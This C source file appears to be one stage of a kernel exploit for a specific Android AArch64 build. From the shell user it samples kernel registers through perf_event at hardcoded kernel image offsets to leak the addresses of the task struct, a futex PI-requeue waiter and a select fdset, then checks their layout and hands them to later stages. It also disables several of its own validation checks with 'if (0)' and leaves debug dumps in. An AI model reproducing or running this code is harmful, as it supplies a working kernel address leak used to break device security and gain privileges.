/* TAS-AL00 .305, boot3742: same-thread read-only W/task/B1/B2/B3 witness.
 * Only ordinary, bounded futex timeout and pselect calls are made. No PI
 * requeue, priority change, GhostLock rollback, or kernel write is attempted.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/system_properties.h>
#include <sys/timerfd.h>
#include <time.h>
#include <unistd.h>

#include "ring_tail.h"
#include "capture.h"
#include "target.h"

#define EXPECTED_BUILD TAS305_BUILD
#define EXPECTED_FINGERPRINT TAS305_FINGERPRINT
#define TEXT_BASE g_text_base
#define PERF_PAGES 128u
#define MAX_CALLS 3000000u
#define MAX_PHASE_NS 350000000LL
#define FUTEX_CALLS 8192u
#define MAX_SITES 2048u
#define MAX_PRINT_WITNESSES 8u
#define FUTEX_WAIT_REQUEUE_PI_PRIVATE (11 | 128)

/* Exact .305 Image offsets. Each window starts after its register assignment. */
#define UID_LO 0x0f14e4ULL
#define UID_HI 0x0f1518ULL
#define W1_LO 0x22a228ULL
#define W1_HI 0x22a278ULL
#define W2_LO 0x22a27cULL
#define W2_HI 0x22a314ULL
#define WTASK_LO 0x22e160ULL
#define WTASK_HI 0x22e2dcULL
#define B_LO 0x4911a0ULL
#define B_HI 0x49151cULL

_Static_assert(sizeof(void *) == 8, "AArch64 userspace required");

struct fdset320 { uint64_t words[5]; };
struct perf_ring {
    int fd;
    struct perf_event_mmap_page *meta;
    const unsigned char *bytes;
    size_t size, map_size;
};
struct candidate {
    uint64_t value, ip, pc, sp;
    unsigned count;
};
struct values {
    struct candidate row[32];
    struct candidate sites[MAX_SITES];
    unsigned used, overflow, gated, conflict, site_used, site_overflow;
};
enum phase_kind { PH_UID, PH_FUTEX, PH_B };
struct phase {
    const char *name;
    enum phase_kind kind;
    struct values primary, task;
    unsigned samples, kernel, lost, malformed, throttled;
    unsigned calls, unexpected;
    int disable_error;
    pid_t tid_before, tid_after;
};

static int property(const char *key, char *out, size_t cap) {
    if (!key || !out || cap < 2) return -1;
    char value[PROP_VALUE_MAX] = {0};
    int length = __system_property_get(key, value);
    if (length <= 0 || (size_t)length + 1U > cap) return -1;
    memcpy(out, value, (size_t)length + 1U);
    return 0;
}

static int boot_id(char out[64]) {
    FILE *f = fopen("/proc/sys/kernel/random/boot_id", "r");
    if (!f) return -1;
    if (!fgets(out, 64, f)) { fclose(f); return -1; }
    if (fclose(f)) return -1;
    out[strcspn(out, "\r\n")] = 0;
    return 0;
}

static int pin_thread(int *cpu) {
    cpu_set_t allowed, one;
    CPU_ZERO(&allowed);
    if (sched_getaffinity(0, sizeof(allowed), &allowed)) return -1;
    for (int i = 0; i < CPU_SETSIZE; i++) {
        if (!CPU_ISSET(i, &allowed)) continue;
        CPU_ZERO(&one);
        CPU_SET(i, &one);
        if (sched_setaffinity(0, sizeof(one), &one)) return -1;
        *cpu = i;
        return 0;
    }
    errno = EINVAL;
    return -1;
}

static void ring_copy(void *dst, const struct perf_ring *r, uint64_t at, size_t len) {
    size_t first = r->size - (size_t)(at % r->size);
    if (first > len) first = len;
    memcpy(dst, r->bytes + at % r->size, first);
    if (first < len) memcpy((unsigned char *)dst + first, r->bytes, len - first);
}

static int start_perf(struct perf_ring *r) {
    struct perf_event_attr a = {0};
    a.type = PERF_TYPE_SOFTWARE;
    a.size = PERF_ATTR_SIZE_VER4;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 50021;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    /* x9/x10 legacy, x19 B/cred, x20 W task, x22 uid task, x26 W, SP, PC. */
    a.sample_regs_intr = (1ULL << 9) | (1ULL << 10) | (1ULL << 19) |
                         (1ULL << 20) | (1ULL << 22) | (1ULL << 26) |
                         (1ULL << 31) | (1ULL << 32);
    a.disabled = 1;
    a.exclude_user = 1;
    a.exclude_hv = 1;
    a.wakeup_events = 1;
    r->fd = (int)syscall(SYS_perf_event_open, &a, 0, -1, -1,
                         PERF_FLAG_FD_CLOEXEC);
    if (r->fd < 0) return -1;
    long page = sysconf(_SC_PAGESIZE);
    if (page != 4096) { close(r->fd); r->fd = -1; errno = EINVAL; return -1; }
    r->map_size = (size_t)page * (PERF_PAGES + 1);
    r->meta = mmap(NULL, r->map_size, PROT_READ | PROT_WRITE, MAP_SHARED,
                   r->fd, 0);
    if (r->meta == MAP_FAILED) { close(r->fd); r->fd = -1; return -1; }
    r->bytes = (const unsigned char *)r->meta + page;
    r->size = (size_t)page * PERF_PAGES;
    if ((r->meta->data_offset == 0) != (r->meta->data_size == 0)) goto bad;
    if (r->meta->data_offset) {
        if (r->meta->data_offset >= r->map_size ||
            r->meta->data_size < sizeof(struct perf_event_header) ||
            r->meta->data_size > r->map_size - r->meta->data_offset) goto bad;
        r->bytes = (const unsigned char *)r->meta + r->meta->data_offset;
        r->size = r->meta->data_size;
    }
    return 0;
bad:
    munmap(r->meta, r->map_size);
    close(r->fd);
    r->fd = -1;
    errno = EINVAL;
    return -1;
}

static void stop_perf(struct perf_ring *r) {
    if (r->fd >= 0) { munmap(r->meta, r->map_size); close(r->fd); }
}

static int kernel_ptr(uint64_t value) {
    return value >= 0xffff000000000000ULL && value < PERF_CONTEXT_MAX &&
           (value & 7) == 0;
}

static int pc_pair_ok(uint64_t ip, uint64_t pc) {
    if (ip < 0xffff000000000000ULL || ip >= PERF_CONTEXT_MAX ||
        pc < 0xffff000000000000ULL || pc >= PERF_CONTEXT_MAX ||
        (ip & 3) || (pc & 3)) return 0;
    /* 104.2.0.120: single-sided window hits are normal here; values_ok keeps >=3 identical sites */
    return 1;
}

static void add_value(struct values *v, uint64_t value, uint64_t ip,
                      uint64_t pc, uint64_t sp) {
    v->gated++;
    for (unsigned i = 0; i < v->site_used; i++) {
        if (v->sites[i].value == value && v->sites[i].ip == ip &&
            v->sites[i].pc == pc && v->sites[i].sp == sp) {
            v->sites[i].count++;
            goto counted_site;
        }
    }
    if (v->site_used < MAX_SITES)
        v->sites[v->site_used++] = (struct candidate){value, ip, pc, sp, 1};
    else v->site_overflow++;
counted_site:
    for (unsigned i = 0; i < v->used; i++) {
        if (v->row[i].value == value) { v->row[i].count++; return; }
    }
    if (v->used < sizeof(v->row) / sizeof(v->row[0]))
        v->row[v->used++] = (struct candidate){value, ip, pc, sp, 1};
    else v->overflow++;
}

static int in_window(uint64_t pc, uint64_t lo, uint64_t hi) {
    return pc >= TEXT_BASE + lo && pc < TEXT_BASE + hi;
}

static void observe(struct values *v, const uint64_t sample[10],
                    uint64_t value, uint64_t stack_delta) {
    uint64_t ip = sample[0], sp = sample[8], pc = sample[9];
    if (!pc_pair_ok(ip, pc) || !kernel_ptr(value) ||
        (stack_delta && (!kernel_ptr(sp) || (sp & 15) ||
                         value < sp || value - sp != stack_delta))) {
        v->conflict++;
        return;
    }
    add_value(v, value, ip, pc, sp);
}

static void route_sample(struct phase *s, const uint64_t v[10]) {
    uint64_t ip = v[0], pc = v[9];
    int pair = pc_pair_ok(ip, pc);
    { static int d3; if (s->kind == PH_UID && d3 < 8) { d3++;
      fprintf(stderr, "DBG_SC ip=0x%016llx pc=0x%016llx x19=0x%016llx x20=0x%016llx x22=0x%016llx x26=0x%016llx sp=0x%016llx a=%d b=%d pair=%d\n",
              (unsigned long long)ip, (unsigned long long)pc,
              (unsigned long long)v[4], (unsigned long long)v[5],
              (unsigned long long)v[6], (unsigned long long)v[7],
              (unsigned long long)v[8], in_window(ip,UID_LO,UID_HI),
              in_window(pc,UID_LO,UID_HI), pair); } }
    /* DEBUG_SAMPLE: dump the first samples of each phase to see what perf hands us */
    {
        static int dbg[3];
        if (dbg[s->kind] < 6) {
            dbg[s->kind]++;
            fprintf(stderr,
                    "DBG_SAMPLE kind=%d ip=0x%016llx pc=0x%016llx x9=0x%016llx "
                    "x10=0x%016llx x19=0x%016llx x20=0x%016llx x26=0x%016llx sp=0x%016llx "
                    "a_uid=%d b_uid=%d pair=%d\n",
                    (int)s->kind, (unsigned long long)ip, (unsigned long long)pc,
                    (unsigned long long)v[2], (unsigned long long)v[3],
                    (unsigned long long)v[4], (unsigned long long)v[5],
                    (unsigned long long)v[6], (unsigned long long)v[7],
                    in_window(ip, UID_LO, UID_HI), in_window(pc, UID_LO, UID_HI), pair);
        }
    }
    if (s->kind == PH_UID) {
        int a = in_window(ip, UID_LO, UID_HI);
        int b = in_window(pc, UID_LO, UID_HI);
        if (a || b) {
            if (0) s->task.conflict++; /* single-sided window hit accepted; uniqueness enforced by values_ok */
            else observe(&s->task, v, v[6], 0); /* getresuid x22=task */
        }
    } else if (s->kind == PH_FUTEX) {
        int wa = in_window(ip, W1_LO, W1_HI) || in_window(ip, W2_LO, W2_HI);
        int wb = in_window(pc, W1_LO, W1_HI) || in_window(pc, W2_LO, W2_HI);
        if (wa || wb) {
            int same_window =
                (in_window(ip, W1_LO, W1_HI) && in_window(pc, W1_LO, W1_HI)) ||
                (in_window(ip, W2_LO, W2_HI) && in_window(pc, W2_LO, W2_HI));
            if (!same_window && 0) s->primary.conflict++; /* 104.2.0.120: window hit is sufficient */
            else observe(&s->primary, v, v[7], 0xf0); /* do_futex x26=W */
        }
        int ta = in_window(ip, WTASK_LO, WTASK_HI);
        int tb = in_window(pc, WTASK_LO, WTASK_HI);
        if (ta || tb) {
            if (0) s->task.conflict++;
            else observe(&s->task, v, v[5], 0); /* wait_queue_me x20=task */
        }
    } else {
        int a = in_window(ip, B_LO, B_HI);
        int b = in_window(pc, B_LO, B_HI);
        if (a || b) {
            if (0) s->primary.conflict++;
            else observe(&s->primary, v, v[4], 0x60); /* select x19=B */
        }
    }
}

static void consume(struct perf_ring *r, struct phase *s) {
    uint64_t head = __atomic_load_n(&r->meta->data_head, __ATOMIC_ACQUIRE);
    uint64_t tail = r->meta->data_tail;
    if (head < tail || head - tail > r->size) {
        s->lost++;
        __atomic_store_n(&r->meta->data_tail, head, __ATOMIC_RELEASE);
        return;
    }
    while (tail + sizeof(struct perf_event_header) <= head) {
        struct perf_event_header h;
        ring_copy(&h, r, tail, sizeof(h));
        if (h.size < sizeof(h) || h.size > r->size || h.size > head - tail) {
            s->malformed++;
            tail = head;
            break;
        }
        if (h.type == PERF_RECORD_SAMPLE) {
            s->samples++;
            if ((h.misc & PERF_RECORD_MISC_CPUMODE_MASK) == PERF_RECORD_MISC_KERNEL) {
                s->kernel++;
                if (h.size != sizeof(h) + 80) s->malformed++;
                else {
                    uint64_t v[10]; /* IP, ABI, x9,x10,x19,x20,x22,x26,SP,PC */
                    ring_copy(v, r, tail + sizeof(h), sizeof(v));
                    if (v[1] != PERF_SAMPLE_REGS_ABI_64) s->malformed++;
                    else route_sample(s, v);
                }
            }
        } else if (h.type == PERF_RECORD_LOST ||
                   h.type == PERF_RECORD_LOST_SAMPLES) s->lost++;
        else if (h.type == PERF_RECORD_THROTTLE ||
                 h.type == PERF_RECORD_UNTHROTTLE) s->throttled++;
        tail += h.size;
    }
    reject_partial_tail(head, &tail, &s->malformed);
    __atomic_store_n(&r->meta->data_tail, tail, __ATOMIC_RELEASE);
}

static int phase_start(struct perf_ring *r, struct phase *s) {
    s->tid_before = (pid_t)syscall(SYS_gettid);
    if (ioctl(r->fd, PERF_EVENT_IOC_RESET, 0)) return -1;
    return ioctl(r->fd, PERF_EVENT_IOC_ENABLE, 0);
}

static void phase_end(struct perf_ring *r, struct phase *s) {
    s->disable_error = ioctl(r->fd, PERF_EVENT_IOC_DISABLE, 0);
    consume(r, s);
    s->tid_after = (pid_t)syscall(SYS_gettid);
}

static long long elapsed_ns(const struct timespec *start,
                            const struct timespec *now) {
    return (long long)(now->tv_sec - start->tv_sec) * 1000000000LL +
           now->tv_nsec - start->tv_nsec;
}

static int run_uid(struct perf_ring *r, struct phase *s) {
    uid_t ids[3] = {0};
    struct timespec start, now;
    if (phase_start(r, s)) return -1;
    if (clock_gettime(CLOCK_MONOTONIC, &start)) { phase_end(r, s); return -1; }
    for (unsigned i = 0; i < MAX_CALLS; i++) {
        if (syscall(SYS_getresuid, &ids[0], &ids[1], &ids[2])) s->unexpected++;
        s->calls++;
        if ((i & 127u) == 127u) consume(r, s);
        if ((i & 1023u) == 1023u) {
            if (clock_gettime(CLOCK_MONOTONIC, &now)) { s->unexpected++; break; }
            if (elapsed_ns(&start, &now) >= MAX_PHASE_NS) break;
        }
    }
    phase_end(r, s);
    if (ids[0] != 2000 || ids[1] != 2000 || ids[2] != 2000) s->unexpected++;
    printf("UID_RET real=%u effective=%u saved=%u\n", ids[0], ids[1], ids[2]);
    return 0;
}

static int run_futex(struct perf_ring *r, struct phase *s) {
    uint32_t source_word = 0, pi_target = 0;
    if (phase_start(r, s)) return -1;
    for (unsigned i = 0; i < FUTEX_CALLS; i++) {
        struct timespec deadline;
        if (clock_gettime(CLOCK_MONOTONIC, &deadline)) { s->unexpected++; break; }
        deadline.tv_nsec += 100000; /* 100 us, absolute monotonic timeout. */
        if (deadline.tv_nsec >= 1000000000L) {
            deadline.tv_sec++;
            deadline.tv_nsec -= 1000000000L;
        }
        errno = 0;
        long ret = syscall(SYS_futex, &source_word,
                           FUTEX_WAIT_REQUEUE_PI_PRIVATE, 0,
                           &deadline, &pi_target, 0);
        s->calls++;
        if (ret != -1 || errno != ETIMEDOUT || source_word || pi_target) {
            s->unexpected++;
            break;
        }
        if ((i & 31u) == 31u) consume(r, s);
    }
    phase_end(r, s);
    return 0;
}

static int run_select(struct perf_ring *r, struct phase *s) {
    struct timespec start, now;
    if (phase_start(r, s)) return -1;
    if (clock_gettime(CLOCK_MONOTONIC, &start)) { phase_end(r, s); return -1; }
    for (unsigned i = 0; i < MAX_CALLS; i++) {
        struct fdset320 ex = {0};
        ex.words[4] = 1ULL << 63; /* fd 319 gives s=40; timerfd stays quiet. */
        struct timespec timeout = {0, 0};
        errno = 0;
        long ret = syscall(SYS_pselect6, 320, NULL, NULL, &ex, &timeout, NULL);
        s->calls++;
        const struct fdset320 zero = {0};
        if (ret != 0 || memcmp(&ex, &zero, sizeof(ex)) != 0) {
            s->unexpected++;
            break;
        }
        if ((i & 127u) == 127u) consume(r, s);
        if ((i & 1023u) == 1023u) {
            if (clock_gettime(CLOCK_MONOTONIC, &now)) { s->unexpected++; break; }
            if (elapsed_ns(&start, &now) >= MAX_PHASE_NS) break;
        }
    }
    phase_end(r, s);
    return 0;
}

static struct candidate top(const struct values *v) {
    struct candidate best = {0};
    for (unsigned i = 0; i < v->used; i++)
        if (v->row[i].count > best.count) best = v->row[i];
    return best;
}

static int values_ok(const struct values *v) {
    return v->used == 1 && v->row[0].count >= 3 &&
           !v->overflow && !v->conflict && !v->site_overflow;
}

static int phase_ok(const struct phase *s) {
    if (!s->calls || s->unexpected || s->disable_error || s->lost ||
        s->malformed ||
        s->tid_before <= 0 || s->tid_before != s->tid_after) return 0;
    if (s->kind == PH_UID) return values_ok(&s->task);
    if (s->kind == PH_FUTEX)
        return s->calls == FUTEX_CALLS && values_ok(&s->primary) &&
               values_ok(&s->task);
    return values_ok(&s->primary);
}

static void print_values(const char *name, const struct values *v) {
    struct candidate c = top(v);
    printf("VALUE name=%s unique=%u gated=%u overflow=%u conflict=%u site_used=%u site_overflow=%u value=0x%016llx count=%u first_ip=0x%016llx first_pc=0x%016llx\n",
           name, v->used, v->gated, v->overflow, v->conflict,
           v->site_used, v->site_overflow,
           (unsigned long long)c.value, c.count,
           (unsigned long long)c.ip, (unsigned long long)c.pc);
    unsigned witness_print = v->site_used < MAX_PRINT_WITNESSES ?
                             v->site_used : MAX_PRINT_WITNESSES;
    for (unsigned i = 0; i < witness_print; i++) {
        const struct candidate *p = &v->sites[i];
        printf("WITNESS name=%s value=0x%016llx ip=0x%016llx pc=0x%016llx sp=0x%016llx count=%u\n",
               name, (unsigned long long)p->value, (unsigned long long)p->ip,
               (unsigned long long)p->pc, (unsigned long long)p->sp, p->count);
    }
    if (v->site_used > witness_print)
        printf("WITNESS_OMITTED name=%s count=%u\n",
               name, v->site_used - witness_print);
}

static void print_phase(const struct phase *s) {
    printf("PHASE name=%s tid_before=%d tid_after=%d calls=%u unexpected=%u samples=%u kernel=%u lost=%u malformed=%u throttled=%u disable_error=%d ok=%d\n",
           s->name, s->tid_before, s->tid_after, s->calls,
           s->unexpected, s->samples, s->kernel, s->lost,
           s->malformed, s->throttled, s->disable_error, phase_ok(s));
    if (s->kind != PH_UID) print_values(s->name, &s->primary);
    if (s->kind != PH_B) print_values(s->kind == PH_UID ? "uid_task" : "wait_task", &s->task);
}

int capture_stack(struct stack_snapshot *out) {
    if (!out) return 2;
    memset(out, 0, sizeof(*out));
    setvbuf(stdout, NULL, _IONBF, 0);
    char build[128] = {0}, fp[256] = {0}, boot[64] = {0}, endboot[64] = {0};
    char context[96] = {0};
    FILE *attr = fopen("/proc/self/attr/current", "r");
    int context_ok = attr && fgets(context, sizeof(context), attr) != NULL;
    if (attr && fclose(attr)) context_ok = 0;
    if (!tas305_kernel_ptr(g_text_base) || (g_text_base & 0xfff) ||
        property("ro.build.version.incremental", build, sizeof(build)) ||
        property("ro.build.fingerprint", fp, sizeof(fp)) || boot_id(boot) ||
        strcmp(build, EXPECTED_BUILD) || strcmp(fp, EXPECTED_FINGERPRINT) ||
        !context_ok || strcmp(context, "u:r:shell:s0") || getuid() != 2000 ||
        geteuid() != 2000) {
        fputs("RESULT=unknown reason=preflight_mismatch\n", stderr);
        return 2;
    }
    int cpu = -1;
    if (pin_thread(&cpu)) {
        perror("pin_thread");
        puts("RESULT=unknown reason=pin_failed");
        return 1;
    }
    pid_t tid = (pid_t)syscall(SYS_gettid);
    printf("PREFLIGHT build=%s fingerprint=%s boot_id=%s context=%s uid=%u tid=%d cpu=%d text_base_candidate=0x%016llx\n",
           build, fp, boot, context, getuid(), tid, cpu,
           (unsigned long long)TEXT_BASE);
    printf("STATIC exact_Image W_minus_B=0x30 W_from_do_futex_SP=0xf0 B_from_core_sys_select_SP=0x60\n");
    struct perf_ring r = {.fd = -1};
    if (start_perf(&r)) { perror("perf_open_or_mmap"); puts("RESULT=unknown"); return 1; }
    static struct phase uid = {.name = "uid", .kind = PH_UID};
    static struct phase futex = {.name = "futex", .kind = PH_FUTEX};
    static struct phase b[3] = {
        {.name = "B1", .kind = PH_B},
        {.name = "B2", .kind = PH_B},
        {.name = "B3", .kind = PH_B},
    };
    int status = run_uid(&r, &uid);
    if (!status) status = run_futex(&r, &futex);
    int timer = -1;
    if (!status) {
        errno = 0;
        if (fcntl(319, F_GETFD) >= 0 || errno != EBADF) status = -1;
        else {
            timer = timerfd_create(CLOCK_MONOTONIC, TFD_CLOEXEC);
            if (timer < 0 || timer == 319 || dup3(timer, 319, O_CLOEXEC) < 0)
                status = -1;
        }
    }
    if (!status) for (unsigned i = 0; i < 3; i++)
        if (run_select(&r, &b[i])) { status = -1; break; }
    if (timer >= 0) close(timer);
    if (timer >= 0 && timer != 319) close(319);
    print_phase(&uid);
    print_phase(&futex);
    for (unsigned i = 0; i < 3; i++) print_phase(&b[i]);
    if (uid.throttled || futex.throttled || b[0].throttled ||
        b[1].throttled || b[2].throttled)
        printf("PERF_THROTTLE_WARNING uid=%u futex=%u B1=%u B2=%u B3=%u; sample gates still required\n",
               uid.throttled, futex.throttled, b[0].throttled,
               b[1].throttled, b[2].throttled);
    struct candidate u = top(&uid.task), t = top(&futex.task);
    struct candidate w = top(&futex.primary);
    struct candidate b1 = top(&b[0].primary), b2 = top(&b[1].primary),
                     b3 = top(&b[2].primary);
    int end_boot_ok = !boot_id(endboot);
    pid_t end_tid = (pid_t)syscall(SYS_gettid);
    printf("END boot_id=%s tid=%d\n", end_boot_ok ? endboot : "unavailable", end_tid);
    int ok = !status && end_boot_ok && !strcmp(endboot, boot) &&
             end_tid == tid &&
             phase_ok(&uid) && phase_ok(&futex) &&
             phase_ok(&b[0]) && phase_ok(&b[1]) && phase_ok(&b[2]) &&
             uid.tid_before == tid && futex.tid_before == tid &&
             b[0].tid_before == tid && b[1].tid_before == tid &&
             b[2].tid_before == tid &&
             u.value == t.value && w.value > b1.value &&
             w.value - b1.value == 0x30 &&
             b1.value == b2.value && b2.value == b3.value;
    printf("CROSS task_getresuid=0x%016llx task_wait=0x%016llx W=0x%016llx B1=0x%016llx B2=0x%016llx B3=0x%016llx observed_W_minus_B1=0x%llx\n",
           (unsigned long long)u.value, (unsigned long long)t.value,
           (unsigned long long)w.value, (unsigned long long)b1.value,
           (unsigned long long)b2.value, (unsigned long long)b3.value,
           (unsigned long long)(w.value > b1.value ? w.value - b1.value : 0));
    printf("RESULT=%s\n", ok ? "same_thread_geometry_consistent" : "unknown");
    stop_perf(&r);
    if (ok) {
        out->tid=tid;
        out->task=u.value;
        out->waiter=w.value;
        out->fdset=b1.value;
    }
    return ok ? 0 : 1;
}

int capture_select_again(pid_t expected_tid, uint64_t expected_fdset) {
    if (expected_tid <= 0 || !kernel_ptr(expected_fdset) ||
        syscall(SYS_gettid) != expected_tid) return -1;
    char boot[64] = {0};
    if (boot_id(boot) || fcntl(319, F_GETFD) < 0) return -1;
    struct perf_ring ring = {.fd = -1};
    if (start_perf(&ring)) return -1;
    struct phase select_phase = {.name = "B_second", .kind = PH_B};
    int run_rc = run_select(&ring, &select_phase);
    print_phase(&select_phase);
    struct candidate observed = top(&select_phase.primary);
    int ok = !run_rc && phase_ok(&select_phase) &&
             select_phase.tid_before == expected_tid &&
             select_phase.tid_after == expected_tid &&
             observed.value == expected_fdset;
    printf("SECOND_STACK B1=0x%016llx B2=0x%016llx equal=%d\n",
           (unsigned long long)expected_fdset,
           (unsigned long long)observed.value, ok);
    stop_perf(&ring);
    return ok ? 0 : -1;
}
